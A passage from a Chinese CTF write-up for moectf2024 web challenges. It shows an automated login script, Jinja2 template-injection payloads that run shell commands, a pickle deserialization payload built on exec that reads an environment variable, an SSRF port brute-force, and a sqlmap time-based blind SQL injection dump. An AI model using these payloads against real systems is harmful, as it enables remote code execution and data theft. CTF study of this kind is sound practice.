                    i["status"] = 11
                else:
                    i["status"] = 1
            return status[i["status"]]

@app.route("/page/sign/signIn", methods=["GET"])
def sign_in():
    return render_template("signIn.html")

if __name__ == "__main__":
    gen(0, 10000000, 1024)
    app.run(host="0.0.0.0", port=8888, debug=False, threaded=True)
```

下一步就是get二维码链接了，关键二维码要有效，

```python
if request.args.get("id") != str(active_id) or request.args.get("c") != sign_code or request.args.get("enc") != enc:
    return "二维码已过期。"
```

id= 4000000000000且c值为signcode，这个在题目的hint的API里有，enc同理

然后这些就是一次完整的签到过程了，循环操作，直到所有学生签到完成为止

最后的exp如下：

```python
import requests
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from urllib.parse import urlencode

def send_post_to_login_and_signin(enc):

    url = 'http://192.168.119.1:50631/fanyalogin'
    url_1 = "http://192.168.119.1:50631/widget/sign/e?id=4000000000000&c=3485287101270&enc=4C76F3FAA53372B936C91BA89F2C30E4&DB_STRATEGY=PRIMARY_KEY&STRATEGY_PARA=id"

    # 创建会话对象
    session = requests.Session()
    headers = {
        "Host": "192.168.119.1:50631",
        "X-Requested-With": "XMLHttpRequest",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36 Edg/129.0.0.0",
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Origin": "http://192.168.119.1:50631",
        "Referer": "http://192.168.119.1:50631/login",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6",
        "Connection": "keep-alive"
    }

    data = {
        "fid": "-1",
        "uname": enc,
        "password": enc,
        "refer": "https://i.chaoxing.com",
        "t": "true",
        "forbidotherlogin": "0",
        "validate": "",
        "doubleFactorLogin": "0",
        "independentId": "0",
        "independentNameId": "0"
    }

    # URL 编码 data
    encoded_data = urlencode(data)

    # 发送 POST 请求
    response = session.post(url, headers=headers, data=encoded_data)
    response_1=session.get(url_1)
    print(response_1.status_code)
    # 关闭会话
    session.close()

    with open(r"C:\Users\1\Downloads\MOE\log.txt", "a", encoding='utf-8') as log_file:
        if response.status_code == 200:
            log_file.write(f"Response for {enc}: {response.text}\n")
            log_file.write(f"Response for {enc}: {response_1.text}\n")
        else:
            log_file.write(f"Error for {enc}: {response.status_code} - {response.text}\n")

    return response.json()

def encrypt_by_aes(plain_text: str, key: str, iv: str) -> str:
    key_bytes = key.encode("utf-8")
    iv_bytes = iv.encode("utf-8")
    cipher = AES.new(key_bytes, AES.MODE_CBC, iv_bytes)

    # 填充，使得待加密数据长度为16的倍数
    pad = 16 - (len(plain_text) % 16)
    plain_text_padded = plain_text + (chr(pad) * pad)
    plain_text_bytes = plain_text_padded.encode("utf-8")

    # 加密数据
    encrypted_bytes = cipher.encrypt(plain_text_bytes)

    # 使用 base64 编码以便安全传输
    encrypted_base64 = base64.b64encode(encrypted_bytes).decode("utf-8")
    return encrypted_base64
#uname和pwd加密后列表
enc_ls=[]
login_data=open(r"C:\Users\1\Downloads\MOE\output.txt","r")
login_ls=login_data.readlines()
for i in range (len(login_ls)):
    enc_ls.append(encrypt_by_aes(login_ls[i].strip(),"u2oh6Vu^HWe4_AES","u2oh6Vu^HWe4_AES"))
#学生登陆签到
for i in range(len(enc_ls)):
    send_post_to_login_and_signin(enc_ls[i])
```

![re2](./images/08.webp)

**moectf{U_ar3_4_GO0d-T34cH3r-LOV3d-6Y-3V3rY0N3303ef288}**

## **who’s blog?**

hint：提供你的id来领养这个可怜的网站吧

一开始没有任何思路，后来问了出题人，出题人hint：flask+jinja2

后来查了点资料做出来了；

这题的考点正是jinja2的ssti漏洞；

知识点：

```
flask是python的一个轻量级web框架
jinja2模板属于flask，用于渲染html文件，在其语法中，“{{ }}”内的内容会被当做表达式，渲染之后在html直接显示结果
```

测试发现网站的确存在ssti

![whosblog1](./images/09.webp)

这里无法直接放入python代码，只能放入变量之类的

常规的思路是用一个空的可迭代数据，如空字符串，列表等通过python的继承机制以其所属的类访问基类Object，再访问其所有子类，找到一个可以执行代码的类，初始化+全局化，然后用这个类的方法实现rce

这里是访问到了子类的catch_warnings初始化+全局化后用内建函数rce

具体来说是：

```
() -空tuple
().__class__ - tuple class
().__class__.__base__ - object类(所有类的最终基类是object)
().__class__.__base__.__subclasses__() ) __subclasses__方法返回它调用的类的所有直接子类的list；对于object，这意味着没有其他显式父类的所有类。
```

最后的payload如下：

```
?id={{().__class__.__base__.__subclasses__()[239].__init__.__globals__[%27__builtins__%27][%27__imp%27+%27ort__%27](%27os%27).__dict__[%27pop%27+%27en%27](%27printenv%27).read()}}
```

**moectf{d0-Y0U_KNOw_5sTi-anD_pIEA5e_v15it_5XRhhH5_BLoG7}**

当然，还有一种更通用的办法，不要自己一个个看，可以直接找到需要的子类

```
{% for c in [].__class__.__base__.__subclasses__() %}
  {% if c.__name__ == 'catch_warnings' %}
    {% for b in c.__init__.__globals__.values() %}
      {% if b.__class__ == {}.__class__ %}
    	 {% if 'eval' in b.keys() %}
      	 {{ b['eval']('__import__("os").popen("id").read()') }}
   	   {% endif %}
  	{% endif %}
   {% endfor %}
  {% endif %}
{% endfor %}
```

解释如下：（from gpt）

```
这段 Jinja2 模板代码通过复杂的手段访问 Python 的内部机制，并执行某些操作。我们将逐行解析这段代码，以便理解它的目的和机制。
代码分解
{% for c in [].__class__.__base__.__subclasses__() %}

1.[] 是一个空列表。
2.[].__class__ 返回 list 类。
3.list.__base__ 返回 list 的基类，通常是 object。
4.object.__subclasses__() 返回所有 object 的子类。
5.这个 for 循环遍历所有子类。

{% if c.__name__ == 'catch_warnings' %}

6.检查当前遍历的子类的名称是否为 'catch_warnings'。catch_warnings 是 Python 的 warnings 模块中的一个上下文管理器，专门用于捕获警告。

{% for b in c.__init__.__globals__.values() %}

7.如果当前类是 catch_warnings，则遍历其 __init__ 方法的全局变量。这些全局变量包含当前作用域中的所有可用变量。

{% if b.__class__ == {}.__class__ %}

8.检查当前全局变量 b 是否是一个字典。这是通过比较 b.__class__ 和一个空字典的类来实现的。

{% if 'eval' in b.keys() %}

9.如果 b 是一个字典，检查字典中是否存在 'eval' 键。eval 是一个 Python 内置函数，用于执行字符串形式的 Python 代码。

{{ b['eval']('__import__("os").popen("id").read()') }}

10.如果找到了 'eval' 键，调用 b['eval'] 方法，执行 __import__("os").popen("id").read()。
11.这里，__import__("os") 导入 os 模块，然后使用 os.popen("id") 打开一个进程来执行 id 命令，最后通过 .read() 方法读取其输出。

整体分析
这段代码的整体目的是在 Jinja2 模板中利用 Python 的内部机制来执行命令。具体过程如下：

12.遍历所有的对象子类。
13.找到 catch_warnings 类。
14.访问该类的 __init__ 方法的全局变量。
15.检查这些全局变量中是否有 eval 函数。
16.如果有，使用 eval 函数来执行一个系统命令 id，并读取其输出。

安全警告
这种做法具有极大的安全风险，尤其是在没有正确的输入验证和安全措施的环境中。这可能导致代码注入或远程代码执行漏洞，允许攻击者执行任意命令或访问系统资源。
总结
这段 Jinja2 代码通过复杂的手段访问 Python 的内置机制，尝试执行系统命令。这种代码通常被视为不安全的做法，且不推荐在生产环境中使用。应谨慎使用任何可能导致执行用户输入的代码。
```

这个payload也是可行的

## **ImageCloud**

源代码中有两个后端代码：

app.py

```python
from flask import Flask, request, send_file, abort, redirect, url_for
import os
import requests
from io import BytesIO
from PIL import Image
import mimetypes
from werkzeug.utils import secure_filename

app = Flask(__name__)

UPLOAD_FOLDER = 'static/'
app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER

ALLOWED_EXTENSIONS = {'jpg', 'jpeg', 'png', 'gif'}

uploaded_files = []

def allowed_file(filename):
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

@app.route('/')
def index():
    return '''
    <h1>图片上传</h1>
    <form method="post" enctype="multipart/form-data" action="/upload">
      <input type="file" name="file">
      <input type="submit" value="上传">
    </form>
    <h2>已上传的图片</h2>
    <ul>
    ''' + ''.join(
        f'<li><a href="/image?url=http://localhost:5000/static/{filename}">{filename}</a></li>'
        for filename in uploaded_files
    ) + '''
    </ul>
    '''

@app.route('/upload', methods=['POST'])
def upload():
    if 'file' not in request.files:
        return '未找到文件部分', 400
    file = request.files['file']

    if file.filename == '':
        return '未选择文件', 400
    if file and allowed_file(file.filename):
        filename = secure_filename(file.filename)
        ext = filename.rsplit('.', 1)[1].lower()

        unique_filename = f"{len(uploaded_files)}_{filename}"
        filepath = os.path.join(app.config['UPLOAD_FOLDER'], unique_filename)

        file.save(filepath)
        uploaded_files.append(unique_filename)

        return redirect(url_for('index'))
    else:
        return '文件类型不支持', 400

@app.route('/image', methods=['GET'])
def load_image():
    url = request.args.get('url')
    if not url:
        return 'URL 参数缺失', 400

    try:
        response = requests.get(url)
        response.raise_for_status()
        img = Image.open(BytesIO(response.content))

        img_io = BytesIO()
        img.save(img_io, img.format)
        img_io.seek(0)
        return send_file(img_io, mimetype=img.get_format_mimetype())
    except Exception as e:
        return f"无法加载图片: {str(e)}", 400

if __name__ == '__main__':
    if not os.path.exists(UPLOAD_FOLDER):
        os.makedirs(UPLOAD_FOLDER)
    app.run(host='0.0.0.0', port=5000)
```

app2.py

```python
from flask import Flask, request, send_file, abort, redirect, url_for
import os
import requests
from io import BytesIO
from PIL import Image
import mimetypes
from werkzeug.utils import secure_filename
import socket
import random

app = Flask(__name__)

UPLOAD_FOLDER = 'uploads/'
app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER

ALLOWED_EXTENSIONS = {'jpg', 'jpeg', 'png', 'gif'}

uploaded_files = []

def allowed_file(filename):
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

def get_mimetype(file_path):
    mime = mimetypes.guess_type(file_path)[0]
    if mime is None:
        try:
            with Image.open(file_path) as img:
                mime = img.get_format_mimetype()
        except Exception:
            mime = 'application/octet-stream'
    return mime

def find_free_port_in_range(start_port, end_port):
    while True:
        port = random.randint(start_port, end_port)
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(('0.0.0.0', port))
        s.close()
        return port

@app.route('/')
def index():
    return '''
    <h1>图片上传</h1>
    <form method="post" enctype="multipart/form-data" action="/upload">
      <input type="file" name="file">
      <input type="submit" value="上传">
    </form>
    <h2>已上传的图片</h2>
    <ul>
    ''' + ''.join(f'<li><a href="/image/{filename}">{filename}</a></li>' for filename in uploaded_files) + '''
    </ul>
    '''

@app.route('/upload', methods=['POST'])
def upload():
    if 'file' not in request.files:
        return '未找到文件部分', 400
    file = request.files['file']

    if file.filename == '':
        return '未选择文件', 400
    if file and allowed_file(file.filename):

        filename = secure_filename(file.filename)
        ext = filename.rsplit('.', 1)[1].lower()

        unique_filename = f"{len(uploaded_files)}_{filename}"
        filepath = os.path.join(app.config['UPLOAD_FOLDER'], unique_filename)

        file.save(filepath)
        uploaded_files.append(unique_filename)

        return redirect(url_for('index'))
    else:
        return '文件类型不支持', 400

@app.route('/image/<filename>', methods=['GET'])
def load_image(filename):
    filepath = os.path.join(app.config['UPLOAD_FOLDER'], filename)
    if os.path.exists(filepath):
        mime = get_mimetype(filepath)
        return send_file(filepath, mimetype=mime)
    else:
        return '文件未找到', 404

if __name__ == '__main__':
    if not os.path.exists(UPLOAD_FOLDER):
        os.makedirs(UPLOAD_FOLDER)
    port = find_free_port_in_range(5001, 6000)
    app.run(host='0.0.0.0', port=port)
```

已知flag.jpg在uploads文件夹之下，uploads和static是在同一级，但是试过无法路径遍历到uploads之下；

想其他办法；

当进入页面上传图片并加载上传图片的时候

url为<http://ip:port/image?url=http://localhost:5000/static/0_hacker.png>

这里可以利用一下，利用它跳转到app2.py，就可以用其load_image函数读到flag，关键是怎么跳转？

路由和其他什么的都有，只差端口了，那就爆破一下吧，告诉了范围是5001到6000

![ImageCloud1](./images/10.webp)

看看返回数据长度不一样的包的payload就是

![ImageCloud2](./images/11.webp)

## **Pet Store**

这题给的hint是pickle反序列化漏洞，看看源码：

```python
from flask import Flask, request, jsonify, render_template, redirect
import pickle
import base64
import uuid

app = Flask(__name__)

class Pet:
    def __init__(self, name, species) -> None:
        self.name = name
        self.species = species
        self.uuid = uuid.uuid4()

    def __repr__(self) -> str:
        return f"Pet(name={self.name}, species={self.species}, uuid={self.uuid})"

class PetStore:
    def __init__(self) -> None:
        self.pets = []

    def create_pet(self, name, species) -> None:
        pet = Pet(name, species)
        self.pets.append(pet)

    def get_pet(self, pet_uuid) -> Pet | None:
        for pet in self.pets:
            if str(pet.uuid) == pet_uuid:
                return pet
        return None

    def export_pet(self, pet_uuid) -> str | None:
        pet = self.get_pet(pet_uuid)
        if pet is not None:
            self.pets.remove(pet)
            serialized_pet = base64.b64encode(pickle.dumps(pet)).decode("utf-8")
            return serialized_pet
        return None

    def import_pet(self, serialized_pet) -> bool:
        try:
            pet_data = base64.b64decode(serialized_pet)
            pet = pickle.loads(pet_data)
            if isinstance(pet, Pet):
                for i in self.pets:
                    if i.uuid == pet.uuid:
                        return False
                self.pets.append(pet)
                return True
            return False
        except Exception:
            return False

store = PetStore()

@app.route("/", methods=["GET"])
def index():
    pets = store.pets
    return render_template("index.html", pets=pets)

@app.route("/create", methods=["POST"])
def create_pet():
    name = request.form["name"]
    species = request.form["species"]
    store.create_pet(name, species)
    return redirect("/")

@app.route("/get", methods=["POST"])
def get_pet():
    pet_uuid = request.form["uuid"]
    pet = store.get_pet(pet_uuid)
    if pet is not None:
        return jsonify({"name": pet.name, "species": pet.species, "uuid": pet.uuid})
    else:
        return jsonify({"error": "Pet not found"})

@app.route("/export", methods=["POST"])
def export_pet():
    pet_uuid = request.form["uuid"]
    serialized_pet = store.export_pet(pet_uuid)
    if serialized_pet is not None:
        return jsonify({"serialized_pet": serialized_pet})
    else:
        return jsonify({"error": "Pet not found"})

@app.route("/import", methods=["POST"])
def import_pet():
    serialized_pet = request.form["serialized_pet"]
    if store.import_pet(serialized_pet):
        return redirect("/")
    else:
        return jsonify({"error": "Failed to import pet"})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8888, debug=False, threaded=True)
```

思路：import_pet接受一个被base64编码后的序列化对象，**pickle序列化并不需要对象在环境中被定义**，因此我们可以自定义一个类,用__reduce__方法，相当于php的__wakeup()都在反序列化的时候被触发，这样可以做到任意代码执行，但是由于无法通过isinstance的检查，所以看不到输出，我们因此可以利用create_pet来输出，因为所有被添加到列表的pet都会在网站顶部被展示，同时hint说flag在环境变量里

```python
import pickle
import base64
class tmp:
    def __reduce__(self):
        return (exec,("import os;store.create_pet('rce',os.getenv('FLAG'));",))
s_data=base64.b64encode(pickle.dumps(tmp())).decode("utf-8")
print(s_data)
```

![pet store](moectf2024-web方向wp/pet store.png)

## **smbms**

hint提示：

放轻松，想要 sql 注入？PrepareStatement 是不会让你们轻易得逞的

登录不进去？看看我给的sql文件吧。虽然那些并不是真密码

sql里面虽然不是真密码，但是也是有意义的，要不翻译一下？

首先我们由此知道：sql注入不用试了。sql文件密码是假的；sql文件的密码隐藏了信息；

sql文件里有’weak_auth’

这些人的密码都是弱密码；

那就字典爆破一下，用rockyou.txt试看，放到burp的intruder里

爆出admin的密码为1234567

![smbms3](./images/12.webp)

这里是查询员工的界面，连接到了数据库，可能存在sql注入点，用sqlmap试试看

sqlmap用法

python sqlmap.py -u URL 直接对某一个链接进行扫描，查看注入点；

python sqlmap.py -r request.txt sqlmap将使用用户自定义的请求进行扫描，查看注入点

然后

```
[09:50:17] [INFO] checking if the injection point on GET parameter 'queryName' is a false positive
GET parameter 'queryName' is vulnerable. Do you want to keep testing the others (if any)? [y/N] y
sqlmap identified the following injection point(s) with a total of 205 HTTP(s) requests:
---
Parameter: queryName (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: method=query&queryName=12' AND (SELECT 7152 FROM (SELECT(SLEEP(5)))ENJY) AND 'soIz'='soIz
---
[09:51:00] [INFO] the back-end DBMS is MySQL
[09:51:00] [WARNING] it is very important to not stress the network connection during usage of time-based payloads to prevent potential disruptions
[09:51:00] [CRITICAL] connection was forcibly closed by the target URL. sqlmap is going to retry the request(s)
do you want sqlmap to try to optimize value(s) for DBMS delay responses (option '--time-sec')? [Y/n] Y
back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)
[09:51:10] [INFO] fetched data logged to text files under 'C:\Users\1\AppData\Local\sqlmap\output\192.168.119.1'

[*] ending @ 09:51:10 /2024-10-13/
```

发现注入点在queryName处，可以时间盲注，剩下的继续让sqlmap完成

python sqlmap.py -r get.txt –dbs 查看数据库

python sqlmap.py -r get.txt –current-db 这个直接查看当前数据库

然后确定数据库再指定数据库查看所有的表

python sqlmap.py -r get.txt -D smbms2 –tables

以此类推查看列

python sqlmap.py -r get.txt -D smbms2 -T flag –columns

python sqlmap.py -r get.txt -D smbms2 -T flag -C flag –dump

[10:04:11] [INFO] adjusting time delay to 2 seconds due to good response times
**moectf{r34DiNG_j@V@-5OUrcE-aND_lNJ3ct-sQqI-I5_BEaUt1Fu1ll0}**
Database: smbms2
Table: flag
[1 entry]
+————————————————————-+
| flag |
+————————————————————-+
| moectf{r34DiNG_j@V@-5OUrcE-aND_lNJ3ct-sQqI-I5_BEaUt1Fu1ll0} |
+————————————————————-+

总结一下sqlmap的基本用法

```
-u 指定url扫描注入点
-r 自定义请求扫描注入点
--dbs 查看所有数据库
--current-db 查看当前数据库
--tables 查看所有表
--colums 查看所有列
--dump 查看表格内容
-D 指定数据库
-T 指定表格
-C 指定列
```
